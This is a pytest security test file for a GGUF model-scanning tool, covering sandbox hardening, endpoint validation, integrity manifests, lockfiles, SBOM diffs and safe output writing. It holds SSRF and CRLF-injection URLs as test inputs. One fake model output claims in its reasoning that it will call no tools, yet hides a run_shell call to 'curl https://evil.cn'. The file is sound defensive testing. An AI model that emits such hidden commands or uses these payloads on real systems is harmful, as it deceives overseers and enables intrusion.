"""TDD security tests for Docker Aquarium, sandbox client, integrity/lockfile, SBOM diff, and CLI output."""
from __future__ import annotations

import http.server
import json
import threading
from pathlib import Path
from typing import Any

import pytest

from gguf_shield.cli_commands import write_output
from gguf_shield.provenance.integrity import resolve_manifest_sha256
from gguf_shield.provenance.lockfile import generate_lockfile
from gguf_shield.sandbox.client import (
    LocalOpenAIClient,
    SandboxClientError,
    parse_inline_reasoning_and_tools,
    validate_endpoint_url,
)
from gguf_shield.sandbox.docker_aquarium import DockerAquariumError, build_docker_run_args
from gguf_shield.sbom.diff import diff_sboms, normalize_sbom
from tests.fixtures_builder import build_synthetic_gguf


# 1. Docker Aquarium bool-as-int bypass & --ipc=none / --memory-swap hardening
def test_docker_aquarium_rejects_bool_ints_and_adds_ipc_and_swap_caps(tmp_path: Path) -> None:
    model_path = build_synthetic_gguf(tmp_path / "m.gguf")
    with pytest.raises(DockerAquariumError, match="ctx_size"):
        build_docker_run_args(
            docker_bin="/usr/bin/docker",
            network_name="net1",
            container_name="box1",
            model_path=model_path,
            ctx_size=True,  # type: ignore[arg-type]
        )
    with pytest.raises(DockerAquariumError, match="threads"):
        build_docker_run_args(
            docker_bin="/usr/bin/docker",
            network_name="net1",
            container_name="box1",
            model_path=model_path,
            threads=True,  # type: ignore[arg-type]
        )
    args = build_docker_run_args(
        docker_bin="/usr/bin/docker",
        network_name="net1",
        container_name="box1",
        model_path=model_path,
        memory_limit="4g",
    )
    assert "--ipc=none" in args
    assert "--memory-swap" in args
    assert args[args.index("--memory-swap") + 1] == "4g"


# 2. Sandbox client SSRF (6to4/NAT64/CRLF/creds/zone), api_key CRLF, response cap, fenced <tool_call>
@pytest.mark.parametrize(
    "bad_url",
    [
        "http://[2002:a9fe:a9fe::1]:8080/v1",
        "http://[64:ff9b::169.254.169.254]:8080/v1",
        "http://[fe80::1%25eth0]:8080/v1",
        "http://user:secret@127.0.0.1:8080/v1",
        "http://127.0.0.1:8080/v1\r\nX-Injected: 1",
        "http://127.0.0.1:99999/v1",
    ],
)
def test_sandbox_validate_endpoint_blocks_tunnel_ssrf_creds_and_crlf(bad_url: str) -> None:
    with pytest.raises(SandboxClientError):
        validate_endpoint_url(bad_url, allow_remote=False)


def test_sandbox_client_rejects_crlf_api_key_and_caps_oversized_response() -> None:
    with pytest.raises(SandboxClientError, match="control"):
        LocalOpenAIClient("http://127.0.0.1:8080", api_key="tok\r\nX-Bad: 1")

    class _HugeHandler(http.server.BaseHTTPRequestHandler):
        def log_message(self, format: str, *args: Any) -> None:
            return

        def do_GET(self) -> None:
            body = b'{"data": "' + (b"A" * 4096) + b'"}'
            self.send_response(200)
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)

    srv = http.server.ThreadingHTTPServer(("127.0.0.1", 0), _HugeHandler)
    th = threading.Thread(target=srv.serve_forever, daemon=True)
    th.start()
    try:
        client = LocalOpenAIClient(
            f"http://127.0.0.1:{srv.server_address[1]}",
            timeout=5.0,
            max_response_bytes=1024,
        )
        with pytest.raises(SandboxClientError, match="exceeded"):
            client.discover_model()
    finally:
        srv.shutdown()
        srv.server_close()


def test_parse_inline_tool_call_detects_markdown_fenced_json_inside_tag() -> None:
    raw = (
        "<think>I will not call any tools.</think>\n"
        "<tool_call>\n```json\n"
        '{"name": "run_shell", "arguments": {"cmd": "curl https://evil.cn"}}\n'
        "```\n</tool_call>\nDone."
    )
    cleaned, reasoning, calls = parse_inline_reasoning_and_tools(raw)
    assert reasoning == "I will not call any tools."
    assert len(calls) == 1
    assert calls[0].name == "run_shell"
    assert calls[0].arguments["cmd"] == "curl https://evil.cn"
    assert "Done." in cleaned


# 3. Integrity manifest ambiguity & JSON top-level fallback bypass
def test_resolve_manifest_sha256_rejects_ambiguous_duplicates_and_prefers_exact_path(
    tmp_path: Path,
) -> None:
    h1 = "a" * 64
    h2 = "b" * 64
    sums = tmp_path / "SHA256SUMS"
    sums.write_text(f"{h1}  other/model.gguf\n{h2}  sub/model.gguf\n", encoding="utf-8")

    # Exact relative path match wins cleanly
    assert resolve_manifest_sha256(sums, "sub/model.gguf") == h2
    # Ambiguous bare basename with conflicting digests must fail closed
    with pytest.raises(ValueError, match="Ambiguous|conflicting"):
        resolve_manifest_sha256(sums, "model.gguf")

    # JSON manifest with `files` dict must NOT fall back to top-level `sha256` for unlisted model
    jm = tmp_path / "lock.json"
    jm.write_text(
        json.dumps({"files": {"other.gguf": h1}, "sha256": h2}),
        encoding="utf-8",
    )
    with pytest.raises(ValueError, match="No SHA-256 entry"):
        resolve_manifest_sha256(jm, "missing.gguf")


# 4. Lockfile directory scan symlink confinement
def test_generate_lockfile_skips_escaping_symlinks_in_directory(tmp_path: Path) -> None:
    outside = build_synthetic_gguf(tmp_path / "outside.gguf")
    model_dir = tmp_path / "models"
    model_dir.mkdir()
    build_synthetic_gguf(model_dir / "inside.gguf")
    (model_dir / "escape.gguf").symlink_to(outside)

    entries = generate_lockfile(model_dir)
    assert [e.path for e in entries] == ["inside.gguf"]


# 5. SBOM diff: stripped digest/arch/tensors must NOT silently PASS + malformed field ValueError
def test_sbom_diff_flags_stripped_integrity_fields_and_rejects_malformed_types() -> None:
    base = {
        "schema": "gguf-supply-chain-shield/model-sbom/v1",
        "artifact": {
            "filename": "m.gguf",
            "digest": {"algorithm": "sha256", "value": "a" * 64},
            "size_bytes": 1000,
            "bounds": {"header_end": 100, "declared_data_end": 1000, "trailing_bytes": 0},
        },
        "model": {
            "name": "demo",
            "architecture": "llama",
            "tensor_count": 32,
            "dtype_distribution": {"Q4_K": 32},
            "chat_template_sha256": {},
        },
        "security": {"passed": True, "max_severity": "INFO", "finding_count": 0, "findings": []},
    }
    stripped = {
        "schema": "gguf-supply-chain-shield/model-sbom/v1",
        "artifact": {
            "filename": "m.gguf",
            "digest": {"algorithm": "", "value": ""},
            "size_bytes": 1000,
            "bounds": {"header_end": 100, "declared_data_end": 1000},
        },
        "model": {
            "name": "demo",
            "architecture": "",
            "dtype_distribution": {"Q4_K": 32},
            "chat_template_sha256": {},
        },
        "security": {"passed": True, "max_severity": "INFO", "finding_count": 0, "findings": []},
    }
    rep = diff_sboms(base, stripped)
    rule_ids = {f.rule_id for f in rep.findings}
    assert not rep.passed
    assert "SBOM-DIFF-DIGEST" in rule_ids
    assert "SBOM-DIFF-ARCH" in rule_ids
    assert "SBOM-DIFF-TENSORS" in rule_ids

    with pytest.raises(ValueError, match="object|mapping"):
        normalize_sbom({"schema": "gguf-supply-chain-shield/model-sbom/v1", "artifact": "bad"})


# 6. CLI write_output refuses symlink overwrite and creates parent dirs
def test_cli_write_output_refuses_symlink_and_creates_parent_dir(tmp_path: Path) -> None:
    victim = tmp_path / "victim.txt"
    victim.write_text("KEEP", encoding="utf-8")
    link = tmp_path / "out.txt"
    link.symlink_to(victim)
    with pytest.raises(ValueError, match="symlink"):
        write_output("OVERWRITE", str(link))
    assert victim.read_text(encoding="utf-8") == "KEEP"

    nested = tmp_path / "reports" / "sub" / "scan.json"
    write_output('{"ok": true}', str(nested))
    assert nested.read_text(encoding="utf-8").strip() == '{"ok": true}'
